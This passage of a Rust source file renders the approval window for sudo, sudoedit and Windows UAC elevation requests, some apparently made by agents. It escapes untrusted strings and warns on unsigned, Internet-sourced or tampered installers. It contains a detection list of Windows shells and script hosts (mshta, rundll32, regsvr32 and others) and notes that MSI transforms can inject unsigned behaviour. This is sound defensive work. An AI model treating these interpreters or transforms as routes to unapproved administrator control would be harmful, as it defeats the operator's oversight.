//! Platform-independent approval window copy. All host-supplied strings are escaped.

use std::borrow::Cow;

use oshioki_protocol::{
    AuthInvocationV1, AuthRequestV1, ObservedUacTargetV1, RequestV1, UacBinaryInfoV1,
    UacRequestKindV1, UacRequestV1, UacSignatureStatusV1, UacTargetV1, UacTrustStateV1,
    escape_for_terminal,
};

/// Names the account that invoked sudo. The numeric UID is always shown: the
/// name is a host-side lookup that can fail, and the number is what PAM
/// actually captured.
pub fn invoking_user_label(request: &AuthRequestV1) -> String {
    match &request.trusted.invoking_user {
        Some(name) => format!("{name}, uid {}", request.trusted.invoking_uid),
        None => format!("uid {}", request.trusted.invoking_uid),
    }
}

/// Renders the submitted invocation with its status intact. "unavailable" and
/// "truncated:" are part of the text an operator reads, because a partial
/// command line presented as a whole one would be a claim this lane cannot
/// make.
pub fn invocation_label(invocation: &AuthInvocationV1) -> String {
    match invocation {
        AuthInvocationV1::Available { command, argv, .. } => {
            let rendered = quote_argv(argv);
            if rendered.is_empty() {
                command.clone()
            } else {
                rendered
            }
        }
        AuthInvocationV1::Truncated {
            command,
            argv,
            omitted_args,
            ..
        } => {
            let rendered = quote_argv(argv);
            let shown = if rendered.is_empty() {
                command.clone().unwrap_or_else(|| "(none)".to_owned())
            } else {
                rendered
            };
            match omitted_args {
                Some(count) => format!("truncated: {shown} (+{count} more arguments)"),
                None => format!("truncated: {shown}"),
            }
        }
        AuthInvocationV1::Unavailable => "unavailable".to_owned(),
    }
}

/// Renders argv so the boundaries between arguments are visible.
///
/// Joined with plain spaces, `["/tmp/a b"]` and `["/tmp/a", "b"]` render
/// identically, and the operator approves the wrong one of the two. Every
/// argument that is not plainly printable, including the empty one, is
/// wrapped in shell single quotes instead.
pub fn quote_argv(argv: &[String]) -> String {
    argv.iter()
        .map(|argument| quote_argument(argument))
        .collect::<Vec<_>>()
        .join(" ")
}

/// Single-quotes one argument unless every byte of it is unambiguous.
///
/// The escape is the shell's own: a single quote ends the quoted run, adds a
/// backslash-escaped quote, and opens the next run.
pub(crate) fn quote_argument(argument: &str) -> String {
    let plain = !argument.is_empty()
        && argument
            .chars()
            .all(|character| character.is_ascii_alphanumeric() || "@%+=:,./-_".contains(character));
    if plain {
        argument.to_owned()
    } else {
        format!("'{}'", argument.replace('\'', r"'\''"))
    }
}

/// Formats the editor for a `sudoedit` request. When `editor_argv[0]` differs
/// from the resolved `command` binary path (for example bare `SUDO_EDITOR=vim`
/// resolving to `/usr/bin/vim`), both the resolved path and `argv` are shown.
pub fn format_editor(command: &str, editor_argv: &[String]) -> String {
    let argv = quote_argv(editor_argv);
    if argv.is_empty() {
        quote_argument(command)
    } else if editor_argv[0] == command {
        argv
    } else {
        format!("{} (argv {argv})", quote_argument(command))
    }
}

/// Formats the target account for the terminal sudo summary.
pub fn runas_label(runas_uid: u32) -> String {
    if runas_uid == 0 {
        "root (uid 0)".into()
    } else {
        format!("uid {runas_uid}")
    }
}

/// The window's command pane scrolls and must be read to the end. Keep
/// arbitrary-length group lists there instead of adding fixed detail rows.
pub fn execution_details(request: &RequestV1) -> Vec<String> {
    let Some(context) = &request.execution else {
        return Vec::new();
    };
    let mut lines = Vec::new();
    if context.cwd_optional {
        lines.push("If this folder is unavailable, runs in the caller's folder".to_owned());
    }
    for (label, value) in [
        ("Effective UID", context.runas_euid),
        ("GID", context.runas_gid),
        ("Effective GID", context.runas_egid),
    ] {
        if let Some(number) = value {
            lines.push(format!("{label} {number}"));
        }
    }
    if context.preserve_groups {
        lines.push("Keep caller’s supplementary groups".to_owned());
    } else if let Some(groups) = &context.runas_groups {
        lines.push(format!("Supplementary groups {groups:?}"));
    }
    for (label, value) in [
        ("Caller folder", &context.caller_cwd),
        ("Root folder", &context.chroot),
        ("SELinux role", &context.selinux_role),
        ("SELinux type", &context.selinux_type),
        ("AppArmor profile", &context.apparmor_profile),
    ] {
        if let Some(value) = value {
            lines.push(format!("{label} {}", quote_argument(value)));
        }
    }
    if let Some(edit) = &context.edit {
        if edit.files.iter().any(|path| !path.starts_with('/')) {
            lines.push(format!("Working folder: {}", quote_argument(&request.cwd)));
        }
        if edit.follow_symlinks {
            lines.push("Follows symbolic links when opening target files".to_owned());
        }
    }
    lines
}

#[derive(Default)]
struct DisplayCopy {
    escaped_hidden: bool,
}

impl DisplayCopy {
    /// Share the terminal's hidden character list, but preserve backslashes
    /// in paths and shell quoting while disambiguating literal escape prefixes.
    fn text(&mut self, value: &str) -> String {
        let mut rendered = String::with_capacity(value.len());
        let mut rest = value.char_indices();
        while let Some((index, character)) = rest.next() {
            if character == '\\' {
                rendered.push(character);
                if value[index..].starts_with(r"\u{") {
                    rendered.push_str(r"u\u{007b}");
                    rest.next();
                    rest.next();
                }
            } else if character.is_ascii() && !character.is_control() {
                rendered.push(character);
            } else {
                let mut buffer = [0; 4];
                let original: &str = character.encode_utf8(&mut buffer);
                let escaped = escape_for_terminal(original);
                self.escaped_hidden |= escaped != original;
                rendered.push_str(&escaped);
            }
        }
        rendered
    }

    fn title_and_host(
        &mut self,
        action: &str,
        host: &str,
    ) -> (String, (Cow<'static, str>, String)) {
        // Long, complex or untrusted display names belong in a selectable
        // detail row. Keep the action and target legible in the heading.
        if host.len() <= 16
            && host
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b".-_".contains(&b))
        {
            (format!("{action} on {host}"), HIDDEN_DETAIL)
        } else {
            (action.to_owned(), (Cow::Borrowed("Host"), self.text(host)))
        }
    }

    fn environment(&mut self, request: &RequestV1) -> (String, String) {
        let environment = request
            .env
            .iter()
            .map(|entry| {
                // Quote names containing '=' so the boundary is visible.
                let name = if entry.name.contains('=') {
                    format!("'{}'", entry.name.replace('\'', r"'\''"))
                } else {
                    quote_argument(&entry.name)
                };
                format!("{}={}", self.text(&name), self.text(&entry.value))
            })
            .collect::<Vec<_>>()
            .join("\n");
        let label = format!("Environment ({})", request.env.len());
        let body = if environment.is_empty() {
            "No entries".into()
        } else {
            environment
        };
        (label, body)
    }

    fn warning(&self, invocation_status: &str) -> String {
        if self.escaped_hidden && !invocation_status.is_empty() {
            return format!("{invocation_status} Hidden characters are shown as escapes.");
        }
        if self.escaped_hidden {
            return "Hidden characters are shown as escapes.".into();
        }
        invocation_status.into()
    }
}

const HIDDEN_DETAIL: (Cow<'static, str>, String) = (Cow::Borrowed(""), String::new());

/// Known Windows interactive shells and script hosts that confer broad
/// administrator execution power regardless of the host's classification flag.
const WINDOWS_SHELL_BASENAMES: &[&str] = &[
    "cmd.exe",
    "powershell.exe",
    "pwsh.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "rundll32.exe",
    "regsvr32.exe",
    "wt.exe",
    "bash.exe",
    "wsl.exe",
];

/// Extracts the file basename from a Windows or Unix path.
pub fn windows_path_basename(path: &str) -> &str {
    path.rsplit(['\\', '/'])
        .find(|part| !part.is_empty())
        .unwrap_or(path)
}

/// Whether a Windows UAC target launches an interactive shell or script host.
pub fn is_uac_shell_or_interpreter(target: &UacTargetV1) -> bool {
    if target.is_shell_or_interpreter {
        return true;
    }
    let candidates = [
        target.binary.as_ref().map(|b| b.path.as_str()),
        match &target.request_kind {
            UacRequestKindV1::Exe {
                application_name, ..
            } => Some(application_name.as_str()),
            UacRequestKindV1::Com { server_binary, .. } => server_binary.as_deref(),
            UacRequestKindV1::PackagedApp {
                application_name, ..
            } => application_name.as_deref(),
            UacRequestKindV1::Msi { .. } | UacRequestKindV1::ActiveX { .. } => None,
        },
    ];
    candidates.into_iter().flatten().any(|path| {
        let base = windows_path_basename(path);
        WINDOWS_SHELL_BASENAMES
            .iter()
            .any(|shell| base.eq_ignore_ascii_case(shell))
    })
}

fn is_msiexec_binary(binary: &UacBinaryInfoV1) -> bool {
    windows_path_basename(&binary.path).eq_ignore_ascii_case("msiexec.exe")
}

/// Whether a UAC `Exe` request launches `msiexec.exe`.
pub fn is_uac_msiexec_exe(target: &UacTargetV1) -> bool {
    let UacRequestKindV1::Exe {
        application_name, ..
    } = &target.request_kind
    else {
        return false;
    };
    windows_path_basename(application_name).eq_ignore_ascii_case("msiexec.exe")
        || target.binary.as_ref().is_some_and(is_msiexec_binary)
}

/// Whether an `Exe` installer command line (for `msiexec.exe` or when an
/// `msi_package` is present) references MSI transforms (`TRANSFORMS=`, `.mst`)
/// or patches (`PATCH=`, `.msp`), which can inject unsigned behavior alongside
/// a signed `.msi` package.
pub fn has_msi_transforms_or_patches(target: &UacTargetV1) -> bool {
    let UacRequestKindV1::Exe {
        command_line: Some(cmdline),
        ..
    } = &target.request_kind
    else {
        return false;
    };
    if !is_uac_msiexec_exe(target) && target.msi_package.is_none() {
        return false;
    }
    let lower = cmdline.to_ascii_lowercase();
    lower.contains("transforms=")
        || lower.contains("patch=")
        || lower.contains(".mst")
        || lower.contains(".msp")
}

fn uac_primary_binary(target: &UacTargetV1) -> Option<&UacBinaryInfoV1> {
    if let Some(pkg) = target.msi_package.as_ref() {
        Some(pkg)
    } else if is_uac_msiexec_exe(target)
        || (matches!(target.request_kind, UacRequestKindV1::Msi { .. })
            && target.binary.as_ref().is_some_and(is_msiexec_binary))
    {
        // Never let `msiexec.exe`'s Microsoft signature mask an uninspected `.msi`.
        None
    } else {
        target.binary.as_ref()
    }
}

/// Effective signature status of the primary payload for a Windows UAC target.
pub fn uac_effective_signature(target: &UacTargetV1) -> &UacSignatureStatusV1 {
    uac_primary_binary(target).map_or(&UacSignatureStatusV1::Unavailable, |binary| {
        &binary.signature
    })
}

/// Human-readable label for a Windows UAC trust state.
pub fn uac_trust_state_label(state: UacTrustStateV1) -> &'static str {
    match state {
        UacTrustStateV1::Trusted => "Trusted",
        UacTrustStateV1::Untrusted => "Untrusted",
        UacTrustStateV1::Blocked => "Blocked",
        UacTrustStateV1::Unknown => "Unknown",
    }
}

/// Unescaped human-readable publisher label for a Windows UAC request.
pub fn uac_publisher_label(observed: &ObservedUacTargetV1) -> String {
    let ObservedUacTargetV1::Available(target) = observed else {
        return "Unavailable".to_owned();
    };
    match uac_effective_signature(target) {
        UacSignatureStatusV1::Verified { publisher, .. } => {
            return format!("Verified: {publisher}");
        }
        UacSignatureStatusV1::Unsigned => return "Unsigned".to_owned(),
        UacSignatureStatusV1::Invalid { .. } => return "Invalid signature".to_owned(),
        UacSignatureStatusV1::Unavailable => {}
    }
    if let UacRequestKindV1::Msi {
        publisher: Some(publisher),
        ..
    } = &target.request_kind
        && !publisher.is_empty()
    {
        return format!("Unverified claim: {publisher}");
    }
    "Unavailable".to_owned()
}

fn uac_binary_display_name(binary: Option<&UacBinaryInfoV1>) -> Option<&str> {
    binary.and_then(|b| {
        b.product_name
            .as_deref()
            .filter(|s| !s.is_empty())
            .or_else(|| b.file_description.as_deref().filter(|s| !s.is_empty()))
    })
}

/// Unescaped human-readable application name for a Windows UAC request.
pub fn uac_application_label(observed: &ObservedUacTargetV1) -> String {
    let ObservedUacTargetV1::Available(target) = observed else {
        return "Unavailable".to_owned();
    };
    match &target.request_kind {
        UacRequestKindV1::Exe {
            application_name, ..
        } => {
            if let Some(pkg) = target.msi_package.as_ref() {
                uac_binary_display_name(Some(pkg)).map_or_else(
                    || windows_path_basename(&pkg.path).to_owned(),
                    str::to_owned,
                )
            } else {
                uac_binary_display_name(target.binary.as_ref()).map_or_else(
                    || windows_path_basename(application_name).to_owned(),
                    str::to_owned,
                )
            }
        }
        UacRequestKindV1::Msi {
            product_name,
            package_name,
            path,
            ..
        } => product_name
            .as_deref()
            .filter(|s| !s.is_empty())
            .or_else(|| package_name.as_deref().filter(|s| !s.is_empty()))
            .or_else(|| uac_binary_display_name(target.msi_package.as_ref()))
            .or_else(|| path.as_deref().map(windows_path_basename))
            .or_else(|| {
                target
                    .msi_package
                    .as_ref()
                    .map(|b| windows_path_basename(&b.path))
            })
            .unwrap_or("MSI installer")
            .to_owned(),
        UacRequestKindV1::Com {
            clsid,
            friendly_name,
            server_binary,
            ..
        } => friendly_name
            .as_deref()
            .filter(|s| !s.is_empty())
            .or_else(|| uac_binary_display_name(target.binary.as_ref()))
            .or_else(|| server_binary.as_deref().map(windows_path_basename))
            .unwrap_or(clsid.as_str())
            .to_owned(),
        UacRequestKindV1::ActiveX {
            local_install_source,
        } => uac_binary_display_name(target.binary.as_ref())
            .or_else(|| local_install_source.as_deref().map(windows_path_basename))
            .unwrap_or("ActiveX control")
            .to_owned(),
        UacRequestKindV1::PackagedApp {
            application_name,
            package_family_name,
            ..
        } => application_name
            .as_deref()
            .filter(|s| !s.is_empty())
            .or_else(|| uac_binary_display_name(target.binary.as_ref()))
            .or_else(|| package_family_name.as_deref().filter(|s| !s.is_empty()))
            .unwrap_or("Packaged app")
            .to_owned(),
    }
}

/// Unescaped origin label for a Windows UAC request.
pub fn uac_origin_label(observed: &ObservedUacTargetV1) -> &'static str {
    let ObservedUacTargetV1::Available(target) = observed else {
        return "Unavailable";
    };
    let zone = uac_primary_binary(target).and_then(|b| b.zone_id);
    match zone {
        Some(0) => "Local (Zone 0)",
        Some(1) => "Local intranet (Zone 1)",
        Some(2) => "Trusted sites (Zone 2)",
        Some(3) => "Internet (Zone 3)",
        Some(4) => "Restricted sites (Zone 4)",
        Some(_) => "External / unknown zone",
        None => {
            if is_uac_msiexec_exe(target) && target.msi_package.is_none() {
                "Unavailable"
            } else {
                match &target.request_kind {
                    UacRequestKindV1::Com { .. } => "COM elevation",
                    UacRequestKindV1::Msi { .. } => "MSI installer",
                    UacRequestKindV1::ActiveX { .. } => "ActiveX installer",
                    UacRequestKindV1::PackagedApp { .. } => "Packaged app",
                    UacRequestKindV1::Exe { .. } => "Local (no Internet mark)",
                }
            }
        }
    }
}

/// Visual mode for the approval window.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub enum PromptKind {
    #[default]
    Command,
    FileEdit,
    WindowsUac,
}

/// Complete visible copy for one approval. Details carry independent labels
/// and values. Do not add Debug or use these strings in diagnostics.
pub struct ApprovalView {
    pub title: String,
    pub command_label: String,
    pub command: String,
    pub warning: String,
    pub details: [(Cow<'static, str>, String); 7],
    pub environment_label: String,
    pub environment: String,
    pub signature_scope: Cow<'static, str>,
    pub prompt_kind: PromptKind,
    /// Untrusted agent-supplied reason (`OSHIOKI_REASON`), escaped for display.
    pub agent_reason: String,
    /// Safety filter strip tone: `""`, `"checking"`, `"ok"`, or `"warn"`.
    pub filter_tone: String,
    pub filter_title: String,
    pub filter_summary: String,
    pub filter_signals: String,
    /// Optional header-pill opener label (e.g. `"Rex"`, `"WezTerm"`).
    pub opener_label: String,
}

impl ApprovalView {
    #[allow(clippy::too_many_lines)]
    pub fn command(request: &RequestV1) -> Self {
        let mut display = DisplayCopy::default();
        let uid = request.runas_uid;
        let effective = request.execution.as_ref().and_then(|c| c.runas_euid);
        let callers = request
            .pid_chain
            .iter()
            .map(|caller| display.text(caller))
            .collect::<Vec<_>>();
        let caller_chain = if callers.is_empty() {
            "Unavailable".into()
        } else {
            callers.join("  →  ")
        };
        let (environment_label, environment) = display.environment(request);

        if let Some(edit) = request.execution.as_ref().and_then(|c| c.edit.as_ref()) {
            return Self::edit_command(
                request,
                edit,
                effective,
                caller_chain,
                environment_label,
                environment,
                &mut display,
            );
        }

        // v1 sends a number but no platform. Zero indicates elevation for
        // the Unix and Windows producers, with a Unix-specific account name.
        let (action, target) = if let Some(euid) = effective {
            (
                format!("Run as UID {euid}"),
                (
                    Cow::Borrowed("Target account"),
                    format!("Real UID {uid} · effective UID {euid}"),
                ),
            )
        } else if uid == 0 {
            (
                "Run as administrator".into(),
                (
                    Cow::Borrowed("Target account"),
                    "UID 0 · root on Unix · SYSTEM on Windows".into(),
                ),
            )
        } else {
            (format!("Run as UID {uid}"), HIDDEN_DETAIL)
        };
        let (title, host) = display.title_and_host(&action, &request.host);
        let argv = quote_argv(&request.argv);
        let mut command = if argv.is_empty() {
            display.text(&quote_argument(&request.command))
        } else if request.argv[0] != request.command {
            format!(
                "Executable  {}\nArguments  {}",
                display.text(&quote_argument(&request.command)),
                display.text(&argv)
            )
        } else {
            display.text(&argv)
        };
        for line in execution_details(request) {
            command.push('\n');
            command.push_str(&display.text(&line));
        }
        let details = [
            host,
            (
                Cow::Borrowed("Requested by"),
                format!("{} (UID {})", display.text(&request.user), request.uid),
            ),
            target,
            (Cow::Borrowed("Working folder"), display.text(&request.cwd)),
            (Cow::Borrowed("Caller chain"), caller_chain),
            (
                Cow::Borrowed("Requester’s label"),
                display.text(request.session.as_deref().unwrap_or("—")),
            ),
            HIDDEN_DETAIL,
        ];
        let agent_reason = request
            .reason
            .as_deref()
            .filter(|value| !value.is_empty())
            .map(|value| display.text(value))
            .unwrap_or_default();
        Self {
            title,
            command_label: String::new(),
            command,
            warning: display.warning(""),
            details,
            environment_label,
            environment,
            signature_scope: Cow::Borrowed("Signs only this command."),
            prompt_kind: PromptKind::Command,
            agent_reason,
            filter_tone: String::new(),
            filter_title: String::new(),
            filter_summary: String::new(),
            filter_signals: String::new(),
            opener_label: String::new(),
        }
    }

    #[allow(clippy::too_many_lines)]
    fn edit_command(
        request: &RequestV1,
        edit: &oshioki_protocol::v1::EditContext,
        effective: Option<u32>,
        caller_chain: String,
        environment_label: String,
        environment: String,
        display: &mut DisplayCopy,
    ) -> Self {
        let uid = request.runas_uid;
        let target_uid = effective.unwrap_or(uid);
        let target_name = if target_uid == 0 {
            "root".to_owned()
        } else {
            format!("UID {target_uid}")
        };
        let count = edit.files.len();
        let action = if count == 1 {
            format!("Edit file as {target_name}")
        } else {
            format!("Edit {count} files as {target_name}")
        };
        let (title, host) = display.title_and_host(&action, &request.host);
        let command_label = if count == 1 {
            format!("File to write as {target_name}")
        } else {
            format!("Files to write as {target_name}")
        };
        let mut command = edit
            .files
            .iter()
            .map(|path| display.text(&quote_argument(path)))
            .collect::<Vec<_>>()
            .join("\n");
        for line in execution_details(request) {
            command.push('\n');
            command.push_str(&display.text(&line));
        }
        let target = if let Some(euid) = effective {
            (
                Cow::Borrowed("Target account"),
                format!("Real UID {uid} · effective UID {euid}"),
            )
        } else if uid == 0 {
            (Cow::Borrowed("Target account"), "UID 0 · root".into())
        } else {
            (Cow::Borrowed("Target account"), format!("UID {uid}"))
        };
        let user_display = display.text(&request.user);
        let editor_label = Cow::Owned(format!("Editor (as {user_display})"));
        let editor_value = display.text(&format_editor(&request.command, &edit.editor_argv));
        let base_warning = if count == 1 {
            format!(
                "Writes back as {target_name}. Sudo copies the file to a caller-owned temp copy, so even a read-only viewer grants full write access to this path."
            )
        } else {
            format!(
                "Writes back as {target_name}. Sudo copies files to caller-owned temp copies, so even a read-only viewer grants full write access to these paths."
            )
        };
        let details = [
            host,
            (editor_label, editor_value),
            (
                Cow::Borrowed("Requested by"),
                format!("{user_display} (UID {})", request.uid),
            ),
            target,
            (Cow::Borrowed("Working folder"), display.text(&request.cwd)),
            (Cow::Borrowed("Caller chain"), caller_chain),
            (
                Cow::Borrowed("Requester’s label"),
                display.text(request.session.as_deref().unwrap_or("—")),
            ),
        ];
        let agent_reason = request
            .reason
            .as_deref()
            .filter(|value| !value.is_empty())
            .map(|value| display.text(value))
            .unwrap_or_default();
        let signature_scope = if count == 1 {
            Cow::Borrowed("Signs only this file edit.")
        } else {
            Cow::Owned(format!("Signs only editing these {count} files."))
        };
        Self {
            title,
            command_label,
            command,
            warning: display.warning(&base_warning),
            details,
            environment_label,
            environment,
            signature_scope,
            prompt_kind: PromptKind::FileEdit,
            agent_reason,
            filter_tone: String::new(),
            filter_title: String::new(),
            filter_summary: String::new(),
            filter_signals: String::new(),
            opener_label: String::new(),
        }
    }

    pub fn authentication(request: &AuthRequestV1) -> Self {
        let trusted = &request.trusted;
        let mut display = DisplayCopy::default();
        let (title, host) = display.title_and_host("Authenticate sudo", &trusted.host);
        let invocation = &request.submitted.invocation;
        let (cwd, invocation_status) = match invocation {
            AuthInvocationV1::Available { cwd, .. } => (Some(cwd.as_str()), ""),
            AuthInvocationV1::Truncated { cwd, .. } => {
                (cwd.as_deref(), "Host supplied a partial command.")
            }
            AuthInvocationV1::Unavailable => (None, "Host command is unavailable."),
        };
        let command = display.text(&invocation_label(invocation));
        let invoking_uid = trusted.invoking_uid;
        let requester = match &trusted.invoking_user {
            Some(name) => format!("{} (UID {invoking_uid})", display.text(name)),
            None => format!("UID {invoking_uid}"),
        };
        let details = [
            host,
            (Cow::Borrowed("Requested by"), requester),
            (
                Cow::Borrowed("Sudo account"),
                format!(
                    "{} (UID {})",
                    display.text(&trusted.pam_user),
                    trusted.pam_uid
                ),
            ),
            (
                Cow::Borrowed("Working folder"),
                display.text(cwd.unwrap_or("Unavailable")),
            ),
            (
                Cow::Borrowed("Terminal"),
                display.text(trusted.tty.as_deref().unwrap_or("Unavailable")),
            ),
            (
                Cow::Borrowed("Requester’s label"),
                display.text(
                    request
                        .submitted
                        .session
                        .as_deref()
                        .or(request.submitted.agent_label.as_deref())
                        .unwrap_or("—"),
                ),
            ),
            (Cow::Borrowed("PAM service"), display.text(&trusted.service)),
        ];
        let agent_reason = request
            .submitted
            .reason
            .as_deref()
            .filter(|value| !value.is_empty())
            .map(|value| display.text(value))
            .unwrap_or_default();
        Self {
            title,
            command_label: "Command from host (context only)".into(),
            command,
            warning: display.warning(invocation_status),
            details,
            environment_label: String::new(),
            environment: String::new(),
            signature_scope: Cow::Borrowed("Authenticates only this sudo session."),
            prompt_kind: PromptKind::Command,
            agent_reason,
            filter_tone: String::new(),
            filter_title: String::new(),
            filter_summary: String::new(),
            filter_signals: String::new(),
            opener_label: String::new(),
        }
    }

    #[allow(clippy::too_many_lines)]
    pub fn windows_uac(request: &UacRequestV1) -> Self {
        let trusted = &request.trusted;
        let mut display = DisplayCopy::default();
        let (title, host) = display.title_and_host("Approve Windows UAC", &trusted.host);

        let mut warnings: Vec<&'static str> = Vec::new();
        let mut pane_lines: Vec<String> = Vec::new();

        match &request.observed {
            ObservedUacTargetV1::Unavailable { reason } => {
                warnings.push(
                    "Windows did not report the target application — approve only if you initiated this UAC prompt",
                );
                pane_lines.push("Unavailable".to_owned());
                if let Some(reason) = reason {
                    pane_lines.push(format!("Reason: {}", display.text(reason)));
                }
            }
            ObservedUacTargetV1::Available(target) => {
                if is_uac_shell_or_interpreter(target) {
                    warnings.push(
                        "Interactive shell or script host — grants full administrator control",
                    );
                }
                let uninspected_msiexec =
                    is_uac_msiexec_exe(target) && target.msi_package.is_none();
                if uninspected_msiexec {
                    warnings.push(
                        "Installer package could not be inspected — verify the command line below",
                    );
                }
                if has_msi_transforms_or_patches(target) {
                    warnings.push(
                        "Installer command specifies transforms or patches — verify the full command line below",
                    );
                }
                let is_msi_payload = target.msi_package.is_some()
                    || matches!(target.request_kind, UacRequestKindV1::Msi { .. });
                let effective_sig = uac_effective_signature(target);
                match effective_sig {
                    UacSignatureStatusV1::Unsigned => {
                        warnings.push(if is_msi_payload {
                            "Unsigned MSI installer — verify source before approving"
                        } else {
                            "Unsigned application — verify source before approving"
                        });
                    }
                    UacSignatureStatusV1::Invalid { .. } => {
                        warnings.push(if is_msi_payload {
                            "Invalid MSI installer signature — verify source before approving"
                        } else {
                            "Invalid digital signature — verify source before approving"
                        });
                    }
                    UacSignatureStatusV1::Unavailable => {
                        warnings.push(
                            "Digital signature could not be verified — verify source before approving",
                        );
                    }
                    UacSignatureStatusV1::Verified { .. } => {
                        if target.msi_package.is_some()
                            && let Some(binary) = &target.binary
                        {
                            match &binary.signature {
                                UacSignatureStatusV1::Unsigned => {
                                    warnings.push(
                                        "Unsigned application — verify source before approving",
                                    );
                                }
                                UacSignatureStatusV1::Invalid { .. } => {
                                    warnings.push(
                                        "Invalid digital signature — verify source before approving",
                                    );
                                }
                                UacSignatureStatusV1::Verified { .. }
                                | UacSignatureStatusV1::Unavailable => {}
                            }
                        }
                    }
                }
                match target.trust_state {
                    UacTrustStateV1::Trusted => {}
                    UacTrustStateV1::Untrusted => {
                        warnings.push("Windows marked this UAC prompt untrusted");
                    }
                    UacTrustStateV1::Blocked => {
                        warnings.push("Windows marked this UAC prompt blocked");
                    }
                    UacTrustStateV1::Unknown => {
                        warnings.push("Windows UAC trust state is unknown");
                    }
                }
                let is_internet = target
                    .binary
                    .as_ref()
                    .and_then(|b| b.zone_id)
                    .is_some_and(|z| z >= 3)
                    || target
                        .msi_package
                        .as_ref()
                        .and_then(|b| b.zone_id)
                        .is_some_and(|z| z >= 3);
                if is_internet {
                    warnings.push("Downloaded from the Internet — verify the source URL below");
                }

                match &target.request_kind {
                    UacRequestKindV1::Exe {
                        application_name,
                        command_line,
                        dll_param,
                    } => {
                        pane_lines.push(format!("Executable: {}", display.text(application_name)));
                        if let Some(command_line) = command_line {
                            pane_lines
                                .push(format!("Command line: {}", display.text(command_line)));
                        }
                        if let Some(dll_param) = dll_param {
                            pane_lines.push(format!("DLL parameter: {}", display.text(dll_param)));
                        }
                    }
                    UacRequestKindV1::Msi {
                        action,
                        package_name,
                        product_name,
                        publisher,
                        version,
                        path,
                    } => {
                        let primary = path
                            .as_deref()
                            .or(package_name.as_deref())
                            .or(product_name.as_deref())
                            .unwrap_or("MSI installer");
                        pane_lines.push(display.text(primary));
                        if let Some(product_name) = product_name {
                            let mut line = format!("Product: {}", display.text(product_name));
                            if let Some(version) = version {
                                line.push_str(" (");
                                line.push_str(&display.text(version));
                                line.push(')');
                            }
                            pane_lines.push(line);
                        }
                        if let Some(action) = action {
                            pane_lines.push(format!("MSI action: {}", display.text(action)));
                        }
                        if let Some(publisher) = publisher {
                            if matches!(effective_sig, UacSignatureStatusV1::Verified { .. }) {
                                pane_lines
                                    .push(format!("MSI publisher: {}", display.text(publisher)));
                            } else {
                                pane_lines.push(format!(
                                    "MSI publisher: Unverified claim: {}",
                                    display.text(publisher)
                                ));
                            }
                        }
                    }
                    UacRequestKindV1::Com {
                        clsid,
                        friendly_name,
                        server_binary,
                        requestor,
                    } => {
                        pane_lines.push(format!("COM CLSID {}", display.text(clsid)));
                        if let Some(friendly_name) = friendly_name {
                            pane_lines.push(format!("Object: {}", display.text(friendly_name)));
                        }
                        if let Some(server_binary) = server_binary {
                            pane_lines
                                .push(format!("Server binary: {}", display.text(server_binary)));
                        }
                        if let Some(requestor) = requestor {
                            pane_lines.push(format!("Requestor: {}", display.text(requestor)));
                        }
                    }
                    UacRequestKindV1::ActiveX {
                        local_install_source,
                    } => {
                        pane_lines.push("ActiveX control installation".to_owned());
                        if let Some(source) = local_install_source {
                            pane_lines.push(format!("Install source: {}", display.text(source)));
                        }
                    }
                    UacRequestKindV1::PackagedApp {
                        application_name,
                        command_line,
                        package_family_name,
                        application_id,
                    } => {
                        if let Some(application_name) = application_name {
                            pane_lines
                                .push(format!("Executable: {}", display.text(application_name)));
                        } else if command_line.is_none() && package_family_name.is_none() {
                            pane_lines.push("Packaged app".to_owned());
                        }
                        if let Some(command_line) = command_line {
                            pane_lines
                                .push(format!("Command line: {}", display.text(command_line)));
                        }
                        if let Some(family) = package_family_name {
                            pane_lines.push(format!("Package: {}", display.text(family)));
                        }
                        if let Some(app_id) = application_id {
                            pane_lines.push(format!("Application ID: {}", display.text(app_id)));
                        }
                    }
                }

                pane_lines.push(format!(
                    "UAC trust state: {}",
                    uac_trust_state_label(target.trust_state)
                ));

                if let Some(binary) = &target.binary {
                    if let UacSignatureStatusV1::Invalid { reason } = &binary.signature {
                        pane_lines.push(format!("Signature error: {}", display.text(reason)));
                    }
                    if let Some(sha256) = &binary.sha256 {
                        pane_lines.push(format!("SHA-256: {}", display.text(sha256)));
                    }
                    if let Some(host_url) = &binary.host_url {
                        pane_lines.push(format!("Download URL: {}", display.text(host_url)));
                    }
                    if let Some(referrer_url) = &binary.referrer_url {
                        pane_lines.push(format!("Referrer URL: {}", display.text(referrer_url)));
                    }
                }

                if !target.caller_chain.is_empty() {
                    let chain = target
                        .caller_chain
                        .iter()
                        .map(|entry| {
                            format!(
                                "{} ({})",
                                display.text(windows_path_basename(&entry.image)),
                                entry.pid
                            )
                        })
                        .collect::<Vec<_>>()
                        .join("  →  ");
                    pane_lines.push(format!("Caller chain: {chain}"));
                }

                if let Some(msi) = &target.msi_package {
                    let sig = match &msi.signature {
                        UacSignatureStatusV1::Verified { publisher, .. } => {
                            format!("Verified: {}", display.text(publisher))
                        }
                        UacSignatureStatusV1::Unsigned => "Unsigned".to_owned(),
                        UacSignatureStatusV1::Invalid { reason } => {
                            format!("Invalid ({})", display.text(reason))
                        }
                        UacSignatureStatusV1::Unavailable => "Unavailable".to_owned(),
                    };
                    pane_lines.push(format!("MSI package: {} ({sig})", display.text(&msi.path)));
                    if let Some(sha256) = &msi.sha256 {
                        pane_lines.push(format!("MSI SHA-256: {}", display.text(sha256)));
                    }
                    if let Some(host_url) = &msi.host_url {
                        pane_lines.push(format!("MSI Download URL: {}", display.text(host_url)));
                    }
                    if let Some(referrer_url) = &msi.referrer_url {
                        pane_lines
                            .push(format!("MSI Referrer URL: {}", display.text(referrer_url)));
                    }
                }
            }
        }

        let requested_by = match (&trusted.requesting_user, &trusted.requesting_sid) {
            (Some(user), Some(sid)) => {
                format!("{} ({})", display.text(user), display.text(sid))
            }
            (Some(user), None) => display.text(user),
            (None, Some(sid)) => {
                format!("Session {} ({})", trusted.session_id, display.text(sid))
            }
            (None, None) => format!("Session {}", trusted.session_id),
        };
        let elevates_as = format!(
            "{} (Administrator)",
            display.text(&trusted.target_admin_account)
        );
        let publisher = display.text(&uac_publisher_label(&request.observed));
        let application = display.text(&uac_application_label(&request.observed));
        let origin = uac_origin_label(&request.observed).to_owned();
        let prompt = if trusted.secure_desktop {
            "Secure desktop".to_owned()
        } else {
            "Standard desktop".to_owned()
        };

        let details = [
            host,
            (Cow::Borrowed("Requested by"), requested_by),
